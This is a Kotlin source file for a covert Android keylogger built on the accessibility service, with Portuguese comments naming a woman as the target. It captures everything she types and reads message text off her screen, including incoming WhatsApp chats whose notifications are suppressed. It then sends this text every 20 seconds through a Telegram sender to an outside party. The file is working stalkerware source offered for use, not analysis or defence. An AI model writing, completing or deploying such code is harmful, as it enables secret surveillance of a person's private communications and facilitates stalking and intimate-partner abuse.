package com.silent.monitor

import android.accessibilityservice.AccessibilityService
import android.os.Handler
import android.os.Looper
import android.view.accessibility.AccessibilityEvent

/**
 * Captura em TEMPO REAL:
 * 1. tudo que ELA digita (eventos de texto do teclado);
 * 2. tudo que APARECE NA TELA dela — inclusive mensagens recebidas com o chat
 *    aberto, quando o WhatsApp suprime a notificação.
 */
class KeyloggerService : AccessibilityService() {

    private val handler = Handler(Looper.getMainLooper())
    private val buffers = HashMap<String, StringBuilder>()
    private val lastTextByPackage = HashMap<String, String>()
    private val lastScreenScanMs = HashMap<String, Long>()
    /** Última tela (activity) vista por app — dá contexto de "em qual conversa ela estava". */
    private val currentActivity = HashMap<String, String>()

    /** A cada 20 segundos envia o que foi digitado (enviado ao trocar de app também). */
    private val flusher = object : Runnable {
        override fun run() {
            flush()
            handler.postDelayed(this, 20_000)
        }
    }

    override fun onServiceConnected() {
        super.onServiceConnected()
        handler.postDelayed(flusher, 20_000)
    }

    override fun onAccessibilityEvent(event: AccessibilityEvent?) {
        if (event == null || !TelegramSender.configured(this)) return
        val pkg = event.packageName?.toString() ?: return
        if (pkg == packageName) return // ignora a si mesmo

        when (event.eventType) {
            AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED -> {
                val full = event.text.joinToString("") { it.toString() }
                val last = lastTextByPackage[pkg] ?: ""
                // Conta quantos caracteres iniciais são idênticos entre o campo
                // antigo e o novo. Tudo que veio DEPOIS desse ponto é conteúdo novo.
                var common = 0
                val maxCommon = minOf(full.length, last.length)
                while (common < maxCommon && full[common] == last[common]) common++
                val buf = buffers.getOrPut(pkg) { StringBuilder() }
                if (full.length > common) {
                    // conteúdo novo no final: captura a cauda
                    buf.append(full.substring(common))
                } else if (last.length > full.length) {
                    // backspace: remove do buffer os caracteres que ela apagou
                    val toRemove = minOf(last.length - common, buf.length)
                    repeat(toRemove) { if (buf.isNotEmpty()) buf.deleteCharAt(buf.length - 1) }
                }
                lastTextByPackage[pkg] = full
            }

            AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED -> {
                // registra a tela atual (contexto: em qual chat/app ela está)
                event.className?.toString()?.let { currentActivity[pkg] = it }
                flush()
            }

            AccessibilityEvent.TYPE_WINDOW_CONTENT_CHANGED -> {
                // algo mudou na tela: pode ser mensagem RECEBIDA com o chat aberto
                scanScreen(pkg)
            }
        }
    }

    /** Lê os textos visíveis e envia só os inéditos (throttle 1,5s por app). */
    private fun scanScreen(pkg: String) {
        val now = System.currentTimeMillis()
        val last = lastScreenScanMs[pkg] ?: 0L
        if (now - last < 1_500) return
        lastScreenScanMs[pkg] = now

        val root = try { rootInActiveWindow } catch (_: Exception) { null } ?: return
        val texts = ArrayList<String>()
        var visited = 0
        fun walk(node: android.view.accessibility.AccessibilityNodeInfo?) {
            if (node == null || visited > 80) return
            visited++
            val t = node.text?.toString()
            if (!t.isNullOrBlank() && t.length >= 4) texts.add(t)
            for (i in 0 until node.childCount) walk(node.getChild(i))
        }
        walk(root)

        val sent = HashSet<String>()
        for (t in texts.distinct()) {
            if (!sent.add(t)) continue
            if (Dedup.isNew("$pkg|$t")) {
                TelegramSender.sendText(this, "👀 [$pkg] $t")
            }
        }
    }

    private fun flush() {
        if (buffers.isEmpty()) return
        val snapshot = HashMap(buffers)
        buffers.clear()
        for ((pkg, sb) in snapshot) {
            val text = sb.toString().trim()
            if (text.isNotEmpty()) {
                val ctx = currentActivity[pkg]
                val suffix = if (!ctx.isNullOrBlank() && ctx != pkg) "  •  tela: ${ctx.substringAfterLast('.')}" else ""
                TelegramSender.sendText(this, "⌨️ [$pkg]$suffix $text")
            }
        }
    }

    override fun onInterrupt() { }
}
